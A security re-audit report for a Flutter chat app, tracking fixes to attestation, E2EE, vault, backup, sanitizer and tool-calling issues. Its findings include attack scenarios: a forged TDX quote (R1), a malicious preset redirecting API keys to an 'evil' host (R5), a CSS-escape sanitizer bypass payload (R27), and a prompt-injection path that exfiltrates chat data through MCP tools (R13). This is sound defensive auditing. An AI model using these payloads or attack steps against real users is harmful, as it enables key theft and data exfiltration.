# NativeTavern security re-audit — 2026-12-04 (afternoon)

This is a follow-up to [security-audit-2026-12-04.md](security-audit-2026-12-04.md). It checks which of those findings were fixed, and audits the fixes and the rest of the security surface again.

- **Code audited:** a frozen copy of the working tree taken at **14:07:41**. Baseline is `main` at `6353617` plus uncommitted changes. Another agent was still editing and running tests at that time, so later edits are not covered.
- **Line numbers** refer to that snapshot and map 1:1 onto the repo paths.
- **Method:** seven parallel read-only reviews:
  1. vault and at-rest encryption
  2. Venice E2EE message path
  3. Venice TEE attestation
  4. backups and secrets
  5. HTML sanitizer and WebView
  6. imports, DoS and tools/MCP
  7. network, platform and logging

  Every High finding, and most Mediums, were then re-checked against the code. Nothing was executed.
- **Status meanings:**
  - **Verified:** traced and confirmed.
  - **Partly verified:** core claim confirmed, some detail not traced.
  - **Reviewer-reported:** from one review, not independently re-traced.

## Summary

A lot was fixed, and fixed properly:
- the WebView (JS off, allowlist DOM sanitizer, strict CSP, gesture-gated https/mailto links with confirmation)
- cleartext scoping (network security config)
- FLAG_SECURE in `onCreate`
- `dataExtractionRules`
- vault KDF, passphrase policy and backoff
- atomic passphrase change
- refusal of legacy plaintext restores
- endpoint/key stripping on backup import
- the backup KDF iteration clamp
- bounded PNG inflate
- the API-key log line
- mandatory encryption on the main backup UI paths

The remaining problems are mostly about guarantees that are claimed but not enforced:
1. **Attestation is not required to chain to Intel.** A quote with no signature or certificate chain still passes strict mode. "Verified" also does not pin Venice's code measurements.
2. **The Venice response signature is never enforced on the streaming path** that chat uses.
3. **The backup media sidecar (`.ntm`) is uploaded to Drive unencrypted**, and its restore can write anywhere in app storage.
4. **AI presets copy real API keys into plaintext prefs and shared files**, and a malicious preset can redirect the key.
5. **Creating the vault still deletes the existing database** instead of migrating it.
6. **Full prompts and responses are logged in release builds.**

### Suggested fix order
1. R3 (signature enforcement)
2. R1 (require a verified chain in strict mode)
3. R4 (encrypt the sidecar and restrict restore targets)
4. R5 (preset key handling)
5. R8 (release logging)
6. R6 (vault migration)
7. R2 (measurement pinning)
8. Then the Mediums in order.

---

## Part 1 — Status of prior findings

| ID | Prior finding | Status | Evidence / what remains |
|---|---|---|---|
| H1 | Attestation trusts server JSON | **Partly fixed** | Real DCAP-style verification was added: quote ECDSA-P256 signature, QE report binding and signature, PCK chain to a pinned Intel root. REPORTDATA nonce binding is enforced (`venice_tee_service.dart` ~L385-398), and `server_verification` is now informational. **But** the signature and chain are optional, so unsigned or unchained quotes still pass (R1). There is also no MRTD/RTMR pinning and no TCB/CRL check (R2). Verified. |
| H2 | Assistant history sent in plaintext | **Partly fixed** | `veniceFoldAssistantHistory` (default true) folds assistant turns into an encrypted transcript. With the toggle off, assistant turns go out in plaintext even in strict mode (R9). Verified. |
| H3 | Cloud backups are plaintext | **Partly fixed** | The local `.ntb.enc`, Drive and iCloud UI paths now require a passphrase (`requireEncryption: true`). Still open: the media sidecar is plaintext (R4), `requireEncryption` defaults to `false` in the service API, and some notifier paths and plaintext restore remain (R11). Verified for the sidecar and the default. |
| H4 | WebView runs untrusted JS | **Fixed** | `html_webview_widget.dart:50` `javaScriptEnabled: false`; no file or universal access. DOM-based allowlist sanitizer (`lib/core/security/html_sanitizer.dart`). CSP `default-src 'none'` … placed first in `<head>`. Minor CSS-escape gap (R27). Verified. |
| H5 | Any URL scheme launched automatically | **Fixed** | Every navigation is cancelled. Only a main-frame, user-gesture (`hasGesture == true`) https/mailto link goes through `ExternalUrlGuard`, with a confirmation dialog showing the URL. Verified. |
| H6 | Vault creation deletes the existing DB | **Not fixed** (orphan sub-issue fixed) | There is still no `sqlcipher_export`/ATTACH migration anywhere in `lib/`. `vault_gate_app.dart` ~L180-185 always calls `createVault(deleteLegacyPlaintext: true)`. The delete happens *before* the new vault is created and verified. The orphaned-vault case now throws `OrphanedVaultException` instead of deleting. See R6. Verified. |
| H7 | Weak offline resistance, unauthenticated wipe | **Partly fixed** | PBKDF2 raised to 600k (`vault_key_derivation.dart:30`), minimum 12 characters (L33), weak passphrases rejected. A 32-byte device pepper is stored via `flutter_secure_storage` (Keystore-backed EncryptedSharedPreferences). Persistent backoff was added, and the wipe needs a 10 s countdown plus typing `DELETE`. Remaining: still PBKDF2, existing vaults are never upgraded to the new params or pepper (R16), and the wipe has no device-credential gate. |
| H8 | Only the SQLite file is encrypted | **Not fixed; UI reworded** | Avatars, character PNGs, backgrounds, data bank files and `audit/external_calls.jsonl` are still plaintext. The create-vault text now says media is stored outside the DB, but it is vague about what is readable (R18). |
| M1 | API key mirrored to prefs | **Fixed for LLM rows; recurs via AI presets** | `restoreProviderConfigs` no longer writes prefs. The AI preset path copies keys into prefs and export files (R5). |
| M2 | Silent plaintext fallback via `/models` | **Mostly fixed** | `veniceRequireE2ee` (default true) plus strict mode throw when E2EE capability disappears. Plaintext is still reachable through stored settings (`require=false` and `strict=false`) with no per-chat confirmation. Reviewer-reported. |
| M3 | Responses not bound to the attested key; signature failures ignored | **Not fixed (worse on streaming)** | See R3. Verified. |
| M4 | NVIDIA NRAS optional and unsigned | **Partly fixed** | The JWT is now verified against NVIDIA's JWKS, alg is restricted, and `eat_nonce` must equal the client nonce. It is still a manual button, is not part of `policyPassed`, uses an unpinned JWKS with no `iss` check, and is not bound to the CPU quote (R15). Reviewer-reported. |
| M5 | Cleartext HTTP app-wide | **Fixed (with a functional regression)** | `build_android.sh` ~L336-347 adds a network security config with `base-config cleartextTrafficPermitted="false"`, allowing only localhost, 127.0.0.1 and 10.0.2.2. LAN `http://192.168.x.x` servers (Ollama, KoboldCpp, LM Studio) are now blocked, despite code comments saying private networks are allowed (R26). Verified. |
| M6 | Markdown links and remote images | **Partly fixed** | Main chat path fixed: links go through `ExternalUrlGuard`, remote images are click-to-load, `blockRemoteImages` defaults to true, and http is blocked. Remaining: `moments_screen.dart:858` `Image.network(avatarUrl)` ignores the policy (R20), and a dead `extracted_images_widget.dart` has unguarded loads and launches. |
| M7 | No size limits on imports and restores | **Partly fixed** | Fixed: PNG zTXt/iTXt bounded inflate (`png_text_chunks.dart` ~L134-199) and the backup KDF iteration clamp (100k-5M, bound into the AAD). Remaining: EPUB caps trust zip-header sizes; CharX (`import_service.dart:49-54`) has no caps at all; Live2D checks size after inflating; cloud media restore has no caps. See R12. |
| M8 | Plaintext restore, non-atomic rekey | **Fixed** | Legacy plaintext restore now throws. Rekey writes `.pending` metadata first and unlock tries current, then pending. Safety copies are pruned. Note: `SqliteBackupService` (`.ntbackup`) currently has **no callers** in `lib/`, so the restore half lives in dead code. |
| M9 | Malicious backup redirects `apiUrl` | **Fixed for backups; recurs via AI presets** | `_sanitizeImportedGlobalState` strips `apiUrl`, `apiKey`, `customHeaders` and `openRouterProvider`, and the prefs restore is an allowlist. The AI preset import does the same thing unsanitized (R5). |
| L1 | API key prefix logged | **Fixed** | Only `hasApiKey=` is logged now. |
| L2 | Auto-lock uses the wall clock | **Partly fixed** | A monotonic `Stopwatch` is used, but it may not advance during deep sleep (R19). "Never" is still offered. |
| L3 | FLAG_SECURE set late | **Fixed** | MainActivity `onCreate` sets it before `super.onCreate` (`build_android.sh` ~L470-472), and it is forced on while locked. Verified. |
| L4 | Plaintext temp files and clipboard | **Partly fixed** | The clipboard copy was removed. Chat export now deletes its temp file, which may race the share target. The media sidecar and preset export files leak (R4, R5, R23). |
| L5 | Name-based secret scrubbing | **Mostly fixed** | Prefs and file exports are allowlists now. The payload scrubber is still a lossy name blocklist that alters user JSON (R25). |
| L6 | MCP "always allow" persists | **Partly fixed** | Scoped per server and tool, with a risky-name/schema heuristic. The approval UI truncates arguments (R13). |
| L7 | Dead plaintext DB path | **Mostly fixed** | `initialize()` now requires a database. The `AppDatabase()` plaintext constructor still exists, unused. |
| L8 | Attestation cache and badge | **Partly fixed** | The cache is keyed by endpoint and model, not the API key. The badge reset works only while its provider is alive. |
| L9 | No `dataExtractionRules` | **Fixed** | Deny-all for cloud backup and device transfer, plus `allowBackup=false` and `fullBackupContent=false`. Verified. |

---

## Part 2 — Open issues (remaining and new)

### High

**R1. Strict mode accepts an unsigned, unchained TDX quote (H1 remainder). Verified.**
- `venice_tee_service.dart`:
  - ~L188-200: signature verification runs only `if (hasQuoteSignature)`. An all-zero signature and key gives `null`, which is not a failure.
  - L444-453: `passed = failures.isEmpty`. An unchained quote yields `locallyBoundUnchained` with `passed: true`.
- `llm_service.dart` ~L3568 only checks `policyPassed`. The UI shows "E2EE Active" instead of "Verified", but the message is still encrypted to that key.
- Also: certificate chains that are non-PEM, unparseable, expired or not pinned set `pckCertChainVerified=false` without adding a failure (~L1241-1320), and the `catch (_)` blocks in X.509 parsing fail open.
- `test/venice_tee_attestation_test.dart:764` explicitly asserts that an unchained quote passes.
- **Scenario:** a malicious Venice API or TLS MITM:
  1. builds a v4 quote with `teeType=0x81`, a zero signature and `certDataType=0`
  2. puts its own key address in REPORTDATA[0..20] and the client's nonce in [32..64] (the client sends the nonce, so it is known)

  The client then encrypts every prompt to the attacker.
- **Fix:** for E2EE sends in strict mode, require `locallyVerifiedChain`: signature present, `certDataType==6`, inner PEM chain verified to the pinned root, certificates within their validity period. Treat `null` as failure. Update the test.

**R2. "Verified" proves only "some genuine TDX machine", not Venice's code (H1 remainder). Partly verified.**
- MRTD/RTMR/MRSEAM are parsed and displayed but never compared to an allowlist. There is no PCK TCB-status, CRL or QE-identity (MRSIGNER/ISVSVN) check.
- Anyone who rents a TDX VM can produce a fully chained quote with their own key, and it is shown as "E2EE Verified".
- The pinned Intel root constants (`venice_tee_service.dart` ~L24-32) were not checked against Intel's published root.
- **Fix:** pin the expected measurements (or a Venice-signed measurement list), and add TCB/CRL/QE-identity checks. Until then, say in the UI that code identity is not verified.

**R3. The Venice response signature is never enforced on the streaming path (M3). Verified.**
- `_streamVeniceE2eeWithReasoning` declares `throwOnSignatureFailure = false` (`llm_service.dart:3441`). The streaming call at L3870 does not pass it; only the non-streaming caller at L2704 does.
- Even when enabled, only `VeniceSignatureStatus.failed` throws (L3839-3841). An `error` result (404, timeout, blocked `/tee/signature`) passes.
- The check is skipped entirely when the unauthenticated SSE `id` field is missing or auto-verify is off. It also runs after the text has already been yielded and saved.
- Chunks are ECIES-encrypted to the client key only. The client public key travels in a request header, so anyone who sees the request can forge chunks. The signature check passes no `expectedRequest`, so replay is not prevented.
- **Fix:**
  - In strict mode, buffer or hold the message as pending until the signature returns `verified`, and treat anything else as failure.
  - Require the completion id.
  - Pass the request hash into the check.
  - Use per-request state (see R14).

**R4. The backup media sidecar `.ntm` is plaintext and unauthenticated, and its restore can overwrite any app file. Verified.**
- `google_drive_service.dart` ~L399-402 uploads the `.ntm` as `application/zip` next to the encrypted `.ntb`. It contains avatars, chat images, backgrounds, Live2D models, and a manifest with absolute local paths.
- Restore (`cloud_backup_service.dart` ~L1330-1390) decodes with no size caps. It accepts any `relativePath` that passes `_isSafeRelativePath` (no `..`) and `isWithin(root)`, where root is the whole app documents or native-data directory. That includes `vault.sqlite`, `vault_meta.json` and `mcp/settings.json`.
- The manifest `sha256` sits inside the same unauthenticated zip.
- **Scenario:** anyone who can read the Drive folder sees all of the user's images. Anyone who can write to it can replace the sidecar to destroy the vault, point MCP at their own server, or zip-bomb the app on restore.
- **Fix:** encrypt the sidecar with the same envelope, or pack it inside the `.ntb`. Put its hash inside the authenticated `.ntb`. Restrict restore targets to the media directories and extensions. Cap entry count and size.

**R5. AI presets leak API keys and can redirect them (M1/M9 recurrence). Partly verified.**
- `settings_providers.dart` `getAllProviderConfigs` (~L643-660) returns every provider's real `apiKey`.
- Presets are saved to plaintext SharedPreferences (`ai_preset_providers.dart:12,44`, key `ai_custom_presets`).
- `toExportJson` (`ai_preset.dart` ~L90-93) includes `providerSettings`, keys included. It is shared via `getTemporaryDirectory()/<name>.json` (`ai_presets_screen.dart` ~L225-250, 340-350), and that file is never deleted.
- On import, `restoreProviderConfigs` accepts the preset's `apiUrl` unvalidated and fills a missing `apiKey` with the user's current key (~L669-676).
- **Scenario:** the user imports and applies a shared preset containing `providerSettings: {openai: {apiUrl: "https://evil", model: "x"}}`. The next request sends the user's real key to `evil`.
- **Fix:** strip `apiKey` when building presets. Never restore `apiUrl` from a preset without an explicit confirmation showing the host, and require https. Move presets out of prefs. Delete preset export temp files.

**R6. Vault creation deletes the existing database instead of migrating it (H6). Verified.**
- There is no migration code. The plaintext `database.sqlite` is deleted before the new vault is created and verified, so a failed create loses the data too.
- **Fix:** `ATTACH` the plaintext DB to the new SQLCipher DB, run `sqlcipher_export`, verify row counts by opening the new vault, and only then delete the old file (plus `-wal`/`-shm`).

### Medium

**R7. No recovery path if the device pepper is lost. Verified (low likelihood).**
- `_readRequiredPepperIfBound` fails closed with `VaultKeystoreUnavailableException`, which is correct. But there is no recovery key, no warning at creation, and no read-back check of the pepper after `createVault`.
- `getOrCreatePepper` returns an empty pepper on `MissingPluginException`, so the vault is silently created unbound.
- `SqliteBackupService` archives would be unrestorable on another install because the pepper is not included. That code is currently unused.
- **Fix:** read the pepper back after creation. Fail creation if it is empty on Android. Offer a passphrase-wrapped recovery export.

**R8. Full prompts and responses are logged in release builds. Verified.**
- `llm_service.dart` `_log` (~L1644) calls `debugPrint` and `developer.log` with no `kDebugMode` guard. `_logStreamComplete` logs `Full Content:` (L1814) for every non-E2EE provider path, including reasoning text.
- `_logRequest` previews messages.
- `chat_providers.dart:1954-1974` uses raw `print()` on the built context (system prompt and character data) on every generation.
- `DebugLogService` keeps a 1000-entry in-memory buffer when enabled.
- The Venice E2EE stream logs only counts.
- **Scenario:** `adb logcat` (USB debugging) exposes roleplay content regardless of the vault.
- **Fix:** guard all of these with `kDebugMode`, or log lengths only. Delete the `print` block. Redact message bodies in `DebugLogService`.

**R9. Assistant history is plaintext when "fold assistant history" is off, even in strict mode (H2). Verified.**
- **Fix:** in strict or require mode, force folding on or refuse to send.

**R10. TTS, STT, translation, image-generation and embedding API keys are in plaintext SharedPreferences. Partly verified.**
- Verified for TTS (`tts_providers.dart:53`, `tts_service.dart:142`), STT (`stt_providers.dart:50`, `stt_service.dart:126`) and image generation (`image_gen_providers.dart:52`).
- Reviewer-reported for translation (`translation_providers.dart:43`) and embedding (`vector_storage_providers.dart:55`). Per-character voice settings (`character_voice_$id`) are also stored this way.
- **Fix:** move them into the vault DB the way LLM keys are, migrate, and scrub the old prefs.

**R11. Plaintext cloud backup paths remain, and plaintext restore is accepted. Partly verified.**
- `cloud_backup_service.dart` `requireEncryption` defaults to `false` (L393, L417, L1227) and falls back to `jsonEncode`.
- `CloudBackupOperationNotifier.uploadToICloud`/`exportToFile` (`cloud_backup_providers.dart` ~L371-430, 575-620) call it without a passphrase and are reachable from the routed `CloudBackupScreen`.
- `GoogleDriveService.uploadBackup` is plaintext and dead.
- Restore silently accepts non-envelope (plaintext) packages (`_decodeBackupContent` ~L562-579), so an attacker with Drive write access can plant an unauthenticated backup.
- **Fix:** default `requireEncryption` to true or remove the plaintext branch, delete dead code, and reject or warn on plaintext restore.

**R12. Zip size limits trust attacker-controlled header sizes; several importers have no limits. Partly verified.**
- `data_bank_ingestion_service.dart` (EPUB): there is a 50 MB file cap, but entry caps sum `entry.size` from the zip header. The real budget runs after `entry.content` is inflated, and `decodeBytes(..., verify: true)` may inflate first (not traced in archive 4.7.1).
- CharX `importFromCharX`: `readAsBytes` plus `ZipDecoder().decodeBytes` with no caps (verified, `import_service.dart:49-54`).
- Live2D: the post-inflate check is too late.
- Cloud media restore: no caps.
- Plain text, Markdown and HTML data-bank inputs use `readAsBytes` with no cap.
- **Fix:** cap input file size first. Inflate with a streaming counting sink that aborts at the limit. Never trust header sizes.

**R13. Tool-calling gaps. Reviewer-reported.**
- `tool_activity_panel.dart` ~L123-133 truncates approval arguments to 500 characters and 4 lines with no expand option, so a payload can hide after a long benign prefix.
- Read-only built-in tools run without approval and accept arbitrary ids: `built_in_tool_service.dart` ~L731-737 reads variables for any `chat_id`, and ~L863-870 searches any world info.
- Prompt-injection worst case: silently read other chats' data, then exfiltrate it through an always-allowed MCP tool.
- **Fix:** show full arguments, or refuse approval when they are truncated. Scope read-only tools to the current chat and character.

**R14. Venice status and badge are set before verification, and state is global. Reviewer-reported.**
- `e2eeVerified`/`e2eeActive` is set (~L3800) before the signature outcome. With auto-verify off, the badge stays green.
- `veniceSecurityState` and `_lastVenice*` are shared across concurrent chat, summary and memory calls. `verifyLastVeniceSignature` reads the shared attestation instead of the per-request one.
- **Fix:** keep state per request. Show "unverified response" until the signature passes.

**R15. NVIDIA GPU attestation is not part of the policy (M4 remainder). Reviewer-reported.**
- It runs only from a button. It is not bound to the CPU quote or signing key, uses an unpinned JWKS, has no `iss` check, and treats `exp` as optional.

**R16. Existing vaults are never upgraded, and vault metadata iterations are unbounded. Reviewer-reported.**
- `unlockVault` never re-derives with the new parameters or the pepper. `rekeyVault` copies `keystoreBound` from the old metadata.
- `vault_meta.json` `iterations` has no floor or ceiling, so a tampered or restored file can hang unlock before the throttle record runs.
- **Fix:** on successful unlock, rekey to the current params and bind the pepper. Clamp iterations on read.

**R17. "Wipe" does not wipe. Reviewer-reported.**
- `wipeVault` (~L932-944) removes the vault files, legacy DB, pepper and listed prefs. It leaves `avatars/`, `characters/`, `backgrounds/`, `assets/`, `audit/`, `exports/` and other prefs, while the dialog says "permanently delete".
- **Fix:** delete the app data directory, or state exactly what is kept.

**R18. Media and the audit log remain plaintext (H8). Reviewer-reported.**
- The UI text is vague. Either encrypt these files with a vault-derived key, or list explicitly what stays readable.
- The external-call audit log (`external_call_audit_service.dart` ~L142-199) holds hosts, times and capabilities only (no bodies or keys, which is good). But it is unbounded, read whole into memory, and not removed on wipe.

**R19. Auto-lock may not count time spent asleep. Reviewer-reported.**
- Dart `Stopwatch` uses `CLOCK_MONOTONIC`, which excludes suspend time on Android. A 5-minute auto-lock can take much longer in wall time.
- Only `paused` and `hidden` start the timer.
- **Fix:** use `SystemClock.elapsedRealtime` through the security channel, or lock when either the monotonic or the wall-clock elapsed time exceeds the threshold.

**R20. Remote `avatarUrl` is loaded without the image policy. Partly verified.**
- `moments_screen.dart:858` uses `Image.network`. http is allowed and `blockRemoteImages` is ignored. The URL comes from card or backup asset JSON, so it can act as a tracking beacon.
- **Fix:** route it through the same policy.

### Low / Info

- **R21. Redirect handling** (reviewer-reported):
  - LLM `Dio()` instances follow redirects (default), and the consent and local checks in `ExternalCallAuditInterceptor` only see the first URL.
  - `*.local` hostnames are treated as local.
  - Custom key headers (e.g. `x-api-key`) may be forwarded across hosts.
  - Fix: `followRedirects: false` for API calls.
- **R22. Dead risky code:**
  - `lib/presentation/widgets/chat/extracted_images_widget.dart` has an unguarded `launchUrl` and auto-loads http images.
  - `GoogleDriveService.uploadBackup` is plaintext.
  - `backup_service.dart` writes plaintext JSON.
  - The `AppDatabase()` plaintext constructor still exists.
  - `SqliteBackupService` is unused.
  - Delete them so they cannot be reintroduced.
- **R23. Chat export** (reviewer-reported):
  - It is plaintext by design, with no warning or encrypted option.
  - The `finally` delete may race the Android share target.
  - `exportToFile` builds the file name from the unsanitized `character.name`.
- **R24. Backup passphrase policy** is enforced only in the dialog. The service accepts any non-empty string, there is no check that it differs from the vault passphrase, and salt length and envelope size are unbounded on decrypt.
- **R25. Lossy backup scrubbing:** `_sanitizeBackupValue` (`cloud_backup_service.dart` ~L920-960) drops any key containing `secret`, `password`, `cookie`, `oauth` and so on, and re-parses JSON-looking strings. It silently alters user character, world and RPG data.
- **R26. Network security config blocks LAN endpoints.** This is a functional regression from M5. If LAN servers are wanted, add explicit per-host entries or an explanatory error. Do not restore global cleartext. Also, the http warning exists only in `ai_config_screen`; TTS, STT, image-gen and embedding endpoints fail with no explanation.
- **R27. CSS escape double-decode in the sanitizer** (reviewer-reported, suspected):
  - `_decodeCssEscapes` turns `\5c ` into a literal `\` without re-scanning. `background:\5c 75rl(https://evil/x)` survives as `\75rl(` = `url(`.
  - Impact is limited by CSP (`img-src data:` by default). It only matters when remote images are enabled.
  - Fix: reject values that still contain `\` after decoding.
- **R28. Metadata leakage under E2EE (by design):** model id, sampler parameters and seed, exact plaintext lengths (GCM), message and chunk counts, and timing. Consider padding.
- **R29. Fold-mode prefill bug (functional):** when the conversation ends with an assistant turn, folding replaces it with "Continue the conversation naturally as Assistant.", so prefill and continue are broken.
- **R30. Other:**
  - The MCP always-allow heuristic relies on server-controlled names and schemas, and trusts `readOnlyHint`.
  - MCP endpoints are stored in plaintext `mcp/settings.json`. Tokens are correctly kept in secure storage.
  - `rawKeyHex` stays on the Dart heap for the DB lifetime.
  - Pepper read errors in `createVault` surface as untyped exceptions.

---

## Part 3 — Reviewer claims checked and rejected or downgraded

- **"`zeroOverwriteFile` appends instead of overwriting"** (`vault_service.dart:960`, `FileMode.append` then `setPosition(0)`): **likely false positive.** Dart's append mode opens read-write and seeks to the end; it does not set `O_APPEND`, so `setPosition(0)` should overwrite from the start. Confirm with a device test if it matters. Overwrites on flash storage are best-effort anyway; the real crypto-erase is deleting the key or pepper.
- **"`flutter_secure_storage` `resetOnError` silently deletes the pepper":** **rejected.** 9.2.4 is in use, and `resetOnError` defaults to off.
- **"Imported cards can path-traverse via avatar file names":** **rejected.** `import_service.dart:105` always uses `_generateId()`, never a card-supplied id.
- **"Restoring a vault backup on a new device locks the user out (pepper not in backup)":** **downgraded.** True for `SqliteBackupService`, but that service has no callers. Cloud and JSON backups restore data into a fresh vault and don't need the pepper.

## Part 4 — Test coverage gaps

The new tests are substantial: sanitizer vectors, navigation policy, vault crash recovery, backoff, envelope tamper, PNG bombs, and endpoint stripping on import. But:
- Some tests **lock in broken behavior**:
  - `venice_tee_attestation_test.dart:764` (an unchained quote passes)
  - `venice_llm_service_e2ee_test.dart` ~L1031-1090 (streaming does not throw on signature failure; a 404 passes)
- Attestation tests are entirely synthetic: test roots, no real Intel quote or PCK chain. A field-offset error against real data would go unnoticed.
- No tests for:
  - zip headers with forged (lying) sizes
  - CharX, Live2D or cloud-media size caps
  - the media sidecar (encryption, path allowlist)
  - the preset key paths
  - plaintext-restore rejection
  - cleanup-on-failure
  - the fold toggle off in strict mode
  - concurrent Venice calls
  - logs not containing content
  - `build_android.sh` output (network security config, extraction rules, manifest, MainActivity)
- Vault tests use a fake cipher opener with in-memory Drift, not real SQLCipher.

## Not reviewed

- `url_import_service.dart` (follows redirects; SSRF not traced).
- pdfrx internals.
- The world-info and character JSON import paths in depth.
- The full generated AndroidManifest: `android/` is generated by the script and was not in the snapshot.
- `operation_log_repository` payload contents.
- `cloud_backup_providers.dart` import-from-file (~L625+).
- `storage_governance_service.dart`.
- The image-generation prompt path under Venice.
- Any edits made after 14:07:41.
